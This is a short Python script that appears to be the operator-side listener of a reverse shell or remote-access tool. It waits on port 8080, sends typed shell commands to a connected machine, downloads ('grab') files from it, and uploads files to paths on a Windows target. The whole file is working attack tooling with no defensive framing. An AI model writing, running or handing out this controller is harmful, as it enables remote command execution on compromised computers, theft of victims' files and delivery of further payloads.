import socket
import os

def do_send(conn, source_path):
    if os.path.exists(source_path):
        print(f"[*] Sending {source_path}...")
        with open(source_path, 'rb') as f:
            for chunk in iter(lambda: f.read(4096), b''):
                conn.send(chunk)
        import time
        time.sleep(1)
        conn.send(b'DONE_EOF_MARKER')
        print("[+] Send complete.")
    else:
        print("[-] Local file not found.")

def do_grab(conn, filename):
    local_name = "downloaded_" + os.path.basename(filename)
    print(f"[*] Downloading to {local_name}...")
    with open(local_name, 'wb') as f:
        while True:
            chunk = conn.recv(4096)
            if chunk.endswith(b'DONE_EOF_MARKER'):
                f.write(chunk.replace(b'DONE_EOF_MARKER', b''))
                break
            f.write(chunk)
    print(f"[+] Download complete.")

def start_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 8080))
    s.listen(1)
    print("[*] Listening on port 8080...")
    conn, addr = s.accept()
    print(f"[+] Connected to {addr}")

    while True:
        command = input("Shell> ").strip()
        if not command: continue
        
        conn.send(command.encode())

        if command == 'exit':
            break
        elif command.startswith('grab'):
            do_grab(conn, command.split('*')[1])
        elif command.startswith('send'):
            # Format: send*C:\Target\Path\*file.txt
            source = input("Enter local source path: ")
            do_send(conn, source)
            print(conn.recv(4096).decode()) # Wait for client confirmation
        else:
            print(conn.recv(16384).decode(errors='replace'))

if __name__ == "__main__":
    start_server()
